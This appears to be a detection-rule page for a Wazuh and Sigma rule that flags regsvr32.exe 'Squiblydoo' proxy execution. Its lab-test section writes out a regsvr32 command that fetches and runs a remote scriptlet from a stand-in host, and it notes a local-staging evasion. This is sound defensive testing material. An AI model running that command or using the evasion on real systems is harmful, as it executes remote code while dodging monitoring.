# 100102: System Binary Proxy Execution: Regsvr32

| | |
|---|---|
| ATT&CK | T1218.010 (Defense Evasion) |
| Platform | windows |
| Wazuh rule | `100102` level 10 |
| Sigma | `sigma/windows/100102-regsvr32-scrobj-or-remote-sct.yml` |

## Telemetry required
Sysmon Event ID 1 (ProcessCreate).

## Detection logic
regsvr32.exe invoked with /i: pointing at a URL, or with scrobj.dll, the pattern used by the 'Squiblydoo' technique to execute a remote COM scriptlet.

## Known false positives
Rare. Some installers register scrobj.dll; confirm by parent process and path.

## Evasion and blind spots
Scriptlets staged locally with a file path in /i: avoid the URL branch (the scrobj.dll branch still fires). Renamed copies are covered through OriginalFileName.

## Lab test (isolated VM only)
```
regsvr32.exe /s /n /u /i:https://example.invalid/test.sct scrobj.dll
```
Atomic Red Team reference: `Invoke-AtomicTest T1218.010 -ShowDetailsBrief`

## Evidence checklist
Copy `evidence/_template/` to `evidence/100102/` and fill it in. A rule counts as validated only when both files exist.

- [ ] `logtest.txt`: wazuh-logtest output showing rule 100102 firing on the captured event
- [ ] `alert.json`: the real alert from the manager after running the lab test
- [ ] Evasion attempt documented (what you tried, what happened)
- [ ] False-positive review against at least one baseline log set
